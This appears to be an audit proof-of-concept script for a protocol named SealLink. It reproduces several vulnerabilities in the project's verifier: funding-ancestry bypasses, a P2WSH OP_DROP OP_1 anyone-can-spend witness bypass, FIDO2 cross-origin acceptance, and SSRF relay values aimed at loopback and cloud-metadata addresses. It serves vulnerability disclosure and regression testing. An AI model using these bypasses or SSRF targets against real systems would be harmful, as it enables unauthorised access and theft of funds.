#!/usr/bin/env python3
"""
PoC 08 (HIGH H-10, H-11, H-12, H-13; MEDIUM M-08, M-09):
  - H-10 (D18-DEC-4): `0x02` `is_batch_sib_linkage` allows unchecked same-block funding
    ancestry bypass, `seal_tx` same-block funding bypass when `h_T < a_h`, AND
    `ColdNamecoinObserver` falsely refuses legitimate `0x02` batch anchors.
  - H-11 (Witness Profile W): P2WSH `witnessScript` is never validated -> standard-relayed
    anyone-can-spend `OP_DROP OP_1` (`7551`) passes `_tx_satisfies_witness_w` with zero OP_CHECKSIG!
  - H-12 (FIDO2): `allowed_origins` short-circuits BEFORE `rp_id` suffix & `expected_hosts`,
    AND `verify_auth_challenge` skips `_rp_id_matches_service` falling back to `expected_rp_id`.
  - H-13 (SSRF & NIP-19): `NameValue` `nostr.relays` completely bypasses SSRF validation at
    runtime, AND `_validate_nostr_nip19` omits Type 0/2/3 lengths, UTF-8, & mandatory fields.
  - M-08 (FIDO2 & I-JSON): Bare `localhost` HTTPS->HTTP downgrade, `executor_cfg` native
    `allowed_fido2_origins` broken by Step 1, & `clientDataJSON` I-JSON integers > 2^53 - 1.
  - M-09 (`OP_0` & Non-Global IP/DNS): Tier-1 `_parse_update_value` rejects `OP_0` empty
    value `""` (violating SPEC-02 §2.1), & `5f00::1`/`192.88.99.1`/`2001:20::1`/`.internal`/`.local` pass.

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import base64
import copy
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_refusal_matrix as rm
import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
GENESIS_REG = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def _b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")


def _bech32_encode(hrp: str, raw: bytes) -> str:
    charset = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    # Convert 8-bit bytes to 5-bit groups
    acc, bits, ret = 0, 0, []
    for b in raw:
        acc = (acc << 8) | b
        bits += 8
        while bits >= 5:
            bits -= 5
            ret.append((acc >> bits) & 31)
    if bits:
        ret.append((acc << (5 - bits)) & 31)
    def polymod(values):
        gen = [0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3]
        chk = 1
        for val in values:
            top = chk >> 25
            chk = ((chk & 0x1FFFFFF) << 5) ^ val
            for i in range(5):
                if (top >> i) & 1:
                    chk ^= gen[i]
        return chk
    hrp_exp = [ord(x) >> 5 for x in hrp] + [0] + [ord(x) & 31 for x in hrp]
    pm = polymod(hrp_exp + ret + [0, 0, 0, 0, 0, 0]) ^ 1
    chk = [(pm >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(charset[d] for d in ret + chk)


def attack_h10_dec4_0x02_and_ht_same_block_bypasses() -> None:
    fx = rm._base_invocation_fixture()
    g_env = fx["bundle"]["grants"][0]
    gp = g_env["payload"]
    gid = sl.object_id(gp)
    inv_p = copy.deepcopy(fx["invocation"]["payload"])
    pe = inv_p["proof_path"][0]
    iss_txid = pe["issuance_txid"]
    ch = copy.deepcopy(fx["chain"])
    iss_tx = ch["txs"][iss_txid]
    a_h = iss_tx["confirmed_height"]

    # Upgrade issuance tx to 0x02 single-leaf batch
    iss_prep = {"genesis": gp["genesis"], "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}
    leaf_d = sl.signing_digest(iss_prep).hex()
    root_02, proofs_02 = sl.build_merkle_tree([leaf_d])
    f02 = sl.encode_opreturn(0x02, root_02).hex()
    pe["batch_proof"] = proofs_02[leaf_d]
    inv_02 = sl.sign_envelope(inv_p, [fx["_keys"]["agent_req"]["sk"]])
    iss_tx["opreturn_hex"] = f02
    if "outputs" in iss_tx and "0" in iss_tx["outputs"]:
        iss_tx["outputs"]["0"]["script_pubkey_hex"] = f02

    fund_pol = fx["_alice_owner_pol"]
    fund_spk = rm._spk_hex(fund_pol)
    same_blk_gp = _h32("h10-same-blk-grandparent")
    same_blk_f = _h32("h10-same-blk-fund")

    # Control: Spending F:0 at h == a_h -> REFUSE CHAIN_TX_CONSTRUCTION!
    ch_ctrl = copy.deepcopy(ch)
    ch_ctrl["txs"][same_blk_f] = {
        "confirmed_height": a_h,
        "inputs": [rm.make_policy_input(same_blk_gp, 0, fund_pol)],
        "outputs": {"0": {"script_pubkey_hex": fund_spk, "value_sat": 1000}, "1": {"script_pubkey_hex": fund_spk, "value_sat": 1000}},
    }
    ch_ctrl["txs"][iss_txid]["inputs"].append(rm.make_policy_input(same_blk_f, 0, fund_pol))
    rm.normalize_chain_fixture(ch_ctrl)

    # EXPLOIT 10A: Spending F:1 at h == a_h with F's own parent ALSO at h == a_h (or MISSING!) -> ADMIT!
    ch_exp = copy.deepcopy(ch)
    ch_exp["txs"][same_blk_f] = {
        "confirmed_height": a_h,
        "inputs": [rm.make_policy_input(same_blk_gp, 0, fund_pol)],
        "outputs": {"0": {"script_pubkey_hex": fund_spk, "value_sat": 1000}, "1": {"script_pubkey_hex": fund_spk, "value_sat": 1000}},
    }
    ch_exp["txs"][iss_txid]["inputs"].append(rm.make_policy_input(same_blk_f, 1, fund_pol))
    rm.normalize_chain_fixture(ch_exp)
    ch_exp["txs"].pop(same_blk_gp, None)  # F's parent missing completely!

    # EXPLOIT 10B: Same-block funding of seal creation tx T when h_T < a_h (ph_t == h_T < a_h!) -> ADMIT!
    ch_ht = copy.deepcopy(fx["chain"])
    seal_txid = gp["revocation"]["seal"]["txid"]
    h_t = a_h - 1
    ch_ht["txs"][seal_txid]["confirmed_height"] = h_t
    f_seal = _h32("h10-seal-same-blk-fund")
    ch_ht["txs"][f_seal] = {"confirmed_height": h_t, "outputs": {"0": {"script_pubkey_hex": fund_spk, "value_sat": 1000}}}
    ch_ht["txs"][seal_txid]["inputs"] = [rm.make_policy_input(f_seal, 0, fund_pol)]
    rm.normalize_chain_fixture(ch_ht)
    # Restore f_seal to exact h_t (normalize may have shifted funding prevout < h_t)
    ch_ht["txs"][f_seal]["confirmed_height"] = h_t
    ch_ht["txs"][f_seal]["block_hash"] = ch_ht["txs"][seal_txid]["block_hash"]

    # EXPLOIT 10C: ColdNamecoinObserver minimal funding stub omits inputs & vout 0 of sibling T_sib -> falsely REFUSES valid 0x02!
    ch_stub = copy.deepcopy(ch)
    t_sib = _h32("h10-honest-sib-seal-tx")
    ch_stub["txs"][iss_txid]["inputs"].append(rm.make_policy_input(t_sib, 1, fund_pol))
    rm.normalize_chain_fixture(ch_stub)
    # Emulate exact ColdNamecoinObserver._txd_to_view funding_prevouts stub (only confirmed_height, block_hash, outputs["1"] — NO inputs, NO outputs["0"]!)
    ch_stub["txs"][t_sib] = {
        "confirmed_height": a_h,
        "block_hash": ch_stub["txs"][iss_txid]["block_hash"],
        "outputs": {"1": {"script_pubkey_hex": fund_spk}},
    }

    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    r_ctrl = v.admit_and_reserve(inv_02, fx["bundle"], sv.ChainView(ch_ctrl), sv.FencedJournal(_h32("j10c"), chain_scope=("main", GENESIS_MAIN)), fx["executor_cfg"], actual_message_meta={"folder": "Invoices"})
    r_10a = v.admit_and_reserve(inv_02, fx["bundle"], sv.ChainView(ch_exp), sv.FencedJournal(_h32("j10a"), chain_scope=("main", GENESIS_MAIN)), fx["executor_cfg"], actual_message_meta={"folder": "Invoices"})
    r_10b = v.admit_and_reserve(fx["invocation"], fx["bundle"], sv.ChainView(ch_ht), sv.FencedJournal(_h32("j10b"), chain_scope=("main", GENESIS_MAIN)), fx["executor_cfg"], actual_message_meta={"folder": "Invoices"})
    r_10c = v.admit_and_reserve(inv_02, fx["bundle"], sv.ChainView(ch_stub), sv.FencedJournal(_h32("j10s"), chain_scope=("main", GENESIS_MAIN)), fx["executor_cfg"], actual_message_meta={"folder": "Invoices"})

    print("[H-10 - D18-DEC-4 0x02 Sibling-Linkage Bypass, h_T < a_h Bypass, & Adapter False Refusal]")
    print(f"  Control (0x02 spend F:0 at h==a_h):             {r_ctrl.verdict}/{r_ctrl.refusal_code}")
    print(f"  EXPLOIT 10A (0x02 spend F:1, F parent MISSING): {r_10a.verdict}")
    print(f"  EXPLOIT 10B (seal T funded at h_T < a_h):       {r_10b.verdict}")
    print(f"  REGRESSION 10C (honest 0x02 w/ adapter stub):   {r_10c.verdict}/{r_10c.refusal_code}")

    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "CHAIN_TX_CONSTRUCTION"
    assert r_10a.verdict == "ADMIT"
    assert r_10b.verdict == "ADMIT"
    assert r_10c.verdict == "REFUSE" and r_10c.refusal_code == "CHAIN_TX_CONSTRUCTION"


def attack_h11_p2wsh_op_drop_op_1_anyone_can_spend() -> None:
    """
    seallink_verifier.py:2228-2248:
    `_tx_satisfies_witness_w` validates `sha256(wit[-1]) == prev_spk[2:]` and scans `wit[:-1]`
    for allowlisted items + a syntactic BIP-66 DER + 0x01 blob, but NEVER validates `wit[-1]`!
    A standard-relayed P2WSH `OP_DROP OP_1` (`7551`) passes with ZERO OP_CHECKSIG!
    """
    ws_acs = bytes.fromhex("7551")  # OP_DROP OP_1 (anyone-can-spend, standard P2WSH!)
    spk_acs = "0020" + sl.sha256(ws_acs).hex()
    prev_tx = _h32("h11-acs-prev")
    dummy_der_all = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"
    ch = {"network": "main", "genesis": GENESIS_MAIN, "tip_height": 750010, "txs": {prev_tx: {"outputs": {"0": {"script_pubkey_hex": spk_acs}}}}}
    chv = sv.ChainView(ch)
    v = sv.Tier1Verifier()

    # Control: witness without any DER+0x01 item is rejected
    ok_ctrl = v._tx_satisfies_witness_w(
        {"inputs": [{"prev_txid": prev_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", ws_acs.hex()]}]}, chv
    )
    # EXPLOIT: dummy DER+0x01 item dropped by OP_DROP OP_1 passes Witness Profile W!
    ok_exp = v._tx_satisfies_witness_w(
        {"inputs": [{"prev_txid": prev_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [dummy_der_all, ws_acs.hex()]}]}, chv
    )

    print("[H-11 - Witness Profile W P2WSH OP_DROP OP_1 Anyone-Can-Spend Bypass]")
    print(f"  Control (empty sig item):                    {ok_ctrl}")
    print(f"  EXPLOIT (OP_DROP OP_1 + dummy DER+0x01):     {ok_exp} (ZERO OP_CHECKSIG!)")
    assert ok_ctrl is False and ok_exp is True


def attack_h12_and_m08_fido2_and_ijson() -> None:
    """
    H-12:
      12A (`seallink_ref.py:1540-1548`): `allowed_origins` short-circuits BEFORE `rp_id` suffix
          AND `expected_hosts`, enabling cross-service origin confusion (`app2` accepted for `app1`)
          and cross-RP bypass (`evil.org` accepted for `example.com`)!
      12B (`seallink_verifier.py:3638-3654`): `verify_auth_challenge` skips `_rp_id_matches_service`
          when `expected_rp_id` is set and falls back to `frozenset({expected_rp_id})`, admitting
          assertions from `https://example.com` for `service_id="https://other.org"`!
    M-08:
      8A (`seallink_ref.py:1511-1529`): Bare `"localhost"` in `expected_hosts` allows `http://localhost` (HTTPS->HTTP downgrade)!
      8B (`seallink_verifier.py:1725` vs `10847`): `executor_cfg["allowed_fido2_origins"]` native origin fails Step 1!
      8C (`seallink_ref.py:1605-1608`): `clientDataJSON` accepts I-JSON integers > 2^53-1 (`9007199254740993`, `10**308`)!
    """
    # 12A: allowed_origins bypasses expected_hosts AND rp_id suffix!
    ctrl_12a = sl._fido2_origin_matches_rp_id(
        "https://app2.example.com", "example.com", expected_hosts=frozenset({"https://app1.example.com"})
    )
    exp_12a_cross_svc = sl._fido2_origin_matches_rp_id(
        "https://app2.example.com", "example.com",
        allowed_origins=frozenset({"https://app1.example.com", "https://app2.example.com"}),
        expected_hosts=frozenset({"https://app1.example.com"}),
    )
    exp_12a_cross_rp = sl._fido2_origin_matches_rp_id(
        "https://evil.org", "example.com",
        allowed_origins=frozenset({"https://evil.org"}),
        expected_hosts=frozenset({"https://app1.example.com"}),
    )

    # 12B: verify_auth_challenge with expected_rp_id="example.com" admits service_id="https://other.org" signed for origin="https://example.com"!
    sk_ed = sl.sha256(b"h12b-fido2-ed")
    pk_ed = sl.ed25519_pubkey(sk_ed)
    if isinstance(pk_ed, bytes):
        pk_ed = pk_ed.hex()
    fx = rm._base_invocation_fixture()
    ch = copy.deepcopy(fx["chain"])
    alice_pol, alice_reg = fx["_alice_owner_pol"], fx["_alice_reg"]
    aseal_tx = _h32("h12b-aseal")
    ch["txs"][aseal_tx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(_h32("h12b-ain"), 0, alice_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(alice_pol)}}}
    ahead, aproofs = rm.make_salted_auth_set(
        "id/alice",
        [{"alg": "fido2-eddsa", "key": pk_ed, "label": "passkey", "presence": "uv", "rp_id": "example.com", "seal": {"script_policy": alice_pol, "txid": aseal_tx, "vout": 0}}],
        salt_prefix="h12b-auth",
    )
    aman = rm.bind_sets_manifest(ch, "id/alice", alice_pol, alice_reg, auth_head=ahead, seq=1)
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    def _sign_fido2(payload: dict, rp_id: str, origin: str, extra_cd: dict | None = None) -> dict:
        dig = sl.signing_digest(payload)
        ad = sl.sha256(rp_id.encode()) + bytes([0x05]) + (0).to_bytes(4, "big")
        cd_obj = {"challenge": _b64u(dig), "origin": origin, "type": "webauthn.get"}
        if extra_cd:
            cd_obj.update(extra_cd)
        cd = json.dumps(cd_obj, separators=(",", ":")).encode("utf-8")
        sig_raw = sl.ed25519_sign(ad + sl.sha256(cd), sk_ed)
        sig = sig_raw.hex() if isinstance(sig_raw, bytes) else sig_raw
        return {
            "payload": payload,
            "signatures": {
                "policy": {"alg": "fido2-eddsa", "m": 1, "pks": [pk_ed], "rp_id": rp_id},
                "sigs": [{"authenticator_data_hex": ad.hex(), "client_data_hex": cd.hex(), "pk": pk_ed, "sig": sig}],
            },
        }

    now_t = ch["now"]
    nonce_12 = _h32("h12b-nonce")
    cb_12 = _h32("h12b-cb")
    chal_p = {
        "audience": "https://other.org", "auth_alg": "fido2-eddsa", "auth_pubkey": pk_ed,
        "channel_binding": cb_12, "expires_at": now_t + 60,
        "genesis": GENESIS_MAIN, "issued_at": now_t, "name": "id/alice",
        "network": "main", "nonce": nonce_12, "rp_id": "example.com",
        "service_id": "https://other.org", "type": "seallink-auth-challenge/1",
    }
    chal_env = _sign_fido2(chal_p, "example.com", "https://example.com")
    v_12b = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES, expected_rp_id="example.com")
    j_12b = sv.FencedJournal(_h32("j12b"), chain_scope=("main", GENESIS_MAIN))
    j_12b.auth_nonces[nonce_12] = {"purpose": "auth-challenge", "service_id": "https://other.org", "issued_at": now_t, "expires_at": now_t + 60, "audience": "https://other.org", "channel_binding": cb_12}
    r_12b = v_12b.verify_auth_challenge(
        chal_env, chv, j_12b, "https://other.org", {sl.content_addr(aman): aman},
        auth_proof=aproofs[0], expected_audience="https://other.org", expected_channel_binding=cb_12,
    )

    # M-08A: Bare "localhost" expected_hosts admits cleartext http://localhost!
    m08a_http = sl._fido2_origin_matches_rp_id("http://localhost", "localhost", expected_hosts=frozenset({"localhost"}))

    # M-08B: Native origin in executor_cfg["allowed_fido2_origins"] rejected at Step 1 when not on self.allowed_fido2_origins
    native_orig = "android:apk-key-hash:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    chal_nat = _sign_fido2(chal_p, "example.com", native_orig)
    v_no_nat = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES, expected_rp_id="example.com")
    ok_w_nat, code_w_nat = v_no_nat._verify_object_wire(chal_nat, expected_type="seallink-auth-challenge/1")

    # M-08C: clientDataJSON accepts I-JSON integers > 2^53 - 1 (precision loss in binary64!)
    chal_big = _sign_fido2(chal_p, "example.com", "https://example.com", extra_cd={"big": 9007199254740993})
    j_big = sv.FencedJournal(_h32("j-big"), chain_scope=("main", GENESIS_MAIN))
    j_big.auth_nonces[nonce_12] = {"purpose": "auth-challenge", "service_id": "https://other.org", "issued_at": now_t, "expires_at": now_t + 60, "audience": "https://other.org", "channel_binding": cb_12}
    r_big_ijson = v_12b.verify_auth_challenge(
        chal_big, chv, j_big, "https://other.org", {sl.content_addr(aman): aman},
        auth_proof=aproofs[0], expected_audience="https://other.org", expected_channel_binding=cb_12,
    )
    # Control: 10**500 (overflows binary64 to inf) IS rejected
    cd_inf = b'{"challenge":"' + _b64u(sl.signing_digest(chal_p)).encode() + b'","origin":"https://example.com","type":"webauthn.get","big":' + (b"9" * 400) + b"}"
    ok_inf = sl._parse_fido2_client_data(cd_inf)

    print("[H-12 & M-08 - FIDO2 allowed_origins, expected_rp_id Fallback, Localhost HTTP, & I-JSON >2^53-1]")
    print(f"  12A Control (no allowlist, app2 vs app1):          {ctrl_12a}")
    print(f"  12A EXPLOIT (allowlist bypasses expected_hosts):   cross_svc={exp_12a_cross_svc}, cross_rp={exp_12a_cross_rp}")
    print(f"  12B EXPLOIT (service_id=other.org w/ example.com): {r_12b.verdict}")
    print(f"  M-08A (bare localhost accepts http://localhost):   {m08a_http}")
    print(f"  M-08B (Step 1 rejects native origin before ecfg):  ok={ok_w_nat}, code={code_w_nat}")
    print(f"  M-08C (clientDataJSON big=2^53+1):                 verdict={r_big_ijson.verdict}, 10^400_rejected={ok_inf is None}")

    assert ctrl_12a is False and exp_12a_cross_svc is True and exp_12a_cross_rp is True
    assert r_12b.verdict == "ADMIT"
    assert m08a_http is True
    assert ok_w_nat is False and code_w_nat == "WIRE_SIGNATURE"
    assert r_big_ijson.verdict == "ADMIT" and ok_inf is None


def attack_h13_and_m09_ssrf_nip19_and_op0_empty_value() -> None:
    v = sv.Tier1Verifier()
    pk_x = rm._kp("h13-nostr-pk")["xonly"]
    pol = rm._kp("h13-own")
    own_pol = {"kind": "key", "pk": pol["comp"]}
    spk = bytes.fromhex(rm._spk_hex(own_pol))

    # H-13A: NameValue nostr.relays accepts loopback & link-local cloud metadata wss:// URIs!
    val_ssrf = {"nostr": {"names": {"_": pk_x}, "relays": {pk_x: ["wss://127.0.0.1:8080", "wss://169.254.169.254/latest", "wss://[::1]"]}}}
    u_ssrf = {"owner_policy": own_pol, "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk, name=b"id/alice", value=sl.jcs_encode(val_ssrf)).hex()}
    parsed_ssrf, err_ssrf = v._parse_update_value(u_ssrf, "id/alice")
    # Control: validate_relay_uri itself DOES reject them!
    assert sl.validate_relay_uri("wss://127.0.0.1:8080") is False
    assert err_ssrf is None and parsed_ssrf is not None

    # H-13B: nostr: NIP-19 TLV omits Type 0/2/3 lengths, UTF-8, and mandatory author/kind!
    # Include a valid Type-1 relay TLV so Bech32 data >= 40 chars (passes _NOSTR_LOCATOR_RE).
    ok_relay_tlv = bytes([1, 23]) + b"wss://relay.example.com"
    bad_nprofile = "nostr:" + _bech32_encode("nprofile", bytes([0, 0]) + ok_relay_tlv)  # 0-byte pubkey!
    bad_nevent = "nostr:" + _bech32_encode("nevent", bytes([0, 1, 0xAA, 2, 1, 0xBB, 3, 1, 0x01]) + ok_relay_tlv)  # 1-byte id/author/kind!
    bad_naddr = "nostr:" + _bech32_encode("naddr", bytes([0, 2, 0xFF, 0xFE]) + ok_relay_tlv)  # invalid UTF-8 + missing author/kind!
    ok_np = sl.validate_locator_uri(bad_nprofile)
    ok_ne = sl.validate_locator_uri(bad_nevent)
    ok_na = sl.validate_locator_uri(bad_naddr)
    # Control: bad relay hint in TLV Type 1 IS rejected
    bad_rel = "nostr:" + _bech32_encode("nevent", bytes([0, 32]) + b"\x11" * 32 + bytes([1, 14]) + b"ws://127.0.0.1")
    assert sl.validate_locator_uri(bad_rel) is False

    # M-09A: Tier-1 _parse_update_value rejects OP_0 empty value "" (violating SPEC-02 §2.1 & Tier-2 parity!)
    u_op0 = {"owner_policy": own_pol, "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk, name=b"id/alice", value=b"").hex()}
    parsed_op0, err_op0 = v._parse_update_value(u_op0, "id/alice")

    # M-09B: Non-global RFC 6890 IP ranges (5f00::/16, 192.88.99.0/24, 2001:20::/28) & .internal / .local pass!
    non_global_ok = {
        u: sl.validate_https_uri(u)
        for u in (
            "https://[5f00::1]/a",
            "https://192.88.99.1/a",
            "https://[2001:20::1]/a",
            "https://metadata.google.internal/computeMetadata/v1/",
            "https://printer.local/admin",
        )
    }

    print("[H-13 & M-09 - NameValue nostr.relays SSRF, NIP-19 TLV Lengths, OP_0 Empty Value, & RFC 6890 Gaps]")
    print(f"  H-13A NameValue nostr.relays SSRF:     err={err_ssrf}, relays={parsed_ssrf['nostr']['relays'][pk_x]}")
    print(f"  H-13B NIP-19 malformed TLV accepted:   nprofile_0B={ok_np}, nevent_1B={ok_ne}, naddr_nonutf8={ok_na}")
    print(f"  M-09A Tier-1 OP_0 empty value:         parsed={parsed_op0}, err={err_op0} (expected {{}}, None per SPEC-02 §2.1)")
    print(f"  M-09B Non-global IP/DNS accepted:      {non_global_ok}")

    assert ok_np is True and ok_ne is True and ok_na is True
    assert parsed_op0 is None and err_op0 == "NAME_VALUE_INVALID"
    assert all(non_global_ok.values())


if __name__ == "__main__":
    attack_h10_dec4_0x02_and_ht_same_block_bypasses()
    attack_h11_p2wsh_op_drop_op_1_anyone_can_spend()
    attack_h12_and_m08_fido2_and_ijson()
    attack_h13_and_m09_ssrf_nip19_and_op0_empty_value()
    print("POC_08_REPRODUCED_OK")
